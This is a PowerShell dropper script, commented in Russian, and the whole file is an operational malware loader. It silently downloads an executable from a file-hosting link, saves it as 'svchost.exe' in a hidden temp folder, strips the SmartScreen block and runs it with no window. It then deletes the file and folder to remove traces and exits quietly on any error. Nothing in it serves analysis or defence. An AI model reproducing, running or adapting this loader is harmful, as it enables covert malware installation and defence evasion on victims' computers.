$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 -bor [Net.SecurityProtocolType]::Tls11 -bor [Net.SecurityProtocolType]::Tls

# НОВАЯ ССЫЛКА
$url = 'https://download944.mediafire.com/7fjjyhsf85jgVyXYriENSlMFAiPJjw8atQpeNWWz23S9LbgXVZTTvHIVMBC4NVD2rMOXgSdy3kuwJ2VngRJfJvuatYvEEF0bvlVpUqaQeohzHH20KDGedNcGA3r-mXG1qV4bBTio3lewCzUu8pUo1uZU4VgnoYfkiuqN_kMwX7IOeRaj/0flysfgz4vkex4e/Update.exe'

$fileName = 'svchost.exe'
$realTemp = [System.IO.Path]::GetTempPath()
$subDir   = Join-Path $realTemp ('.' + [guid]::NewGuid().ToString('N').Substring(0,8))
$destFile = Join-Path $subDir $fileName

try {
    # 1. Папка
    New-Item -ItemType Directory -Path $subDir -Force | Out-Null
    
    # 2. Скачивание (WebClient — самый тихий способ)
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
    $wc.DownloadFile($url, $destFile)
    $wc.Dispose()
    
    # 3. Разблокировка SmartScreen
    Unblock-File -Path $destFile -ErrorAction SilentlyContinue
    
    # 4. Запуск без окна (CreateNoWindow = True)
    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName = $destFile
    $psi.WorkingDirectory = $subDir
    $psi.CreateNoWindow = $true
    $psi.UseShellExecute = $false
    $psi.WindowStyle = [System.Diagnostics.ProcessWindowStyle]::Hidden
    
    $proc = [System.Diagnostics.Process]::Start($psi)
    $proc.WaitForExit(100) | Out-Null
    $proc.Close()
    
    # 5. Очистка следов
    Start-Sleep -Seconds 2
    Remove-Item -Path $destFile -Force -ErrorAction SilentlyContinue
    Remove-Item -Path $subDir -Recurse -Force -ErrorAction SilentlyContinue
} catch {
    # Если что-то упало — тихо выходим, ничего не пишем
    try { Remove-Item -Path $subDir -Recurse -Force } catch {}
}
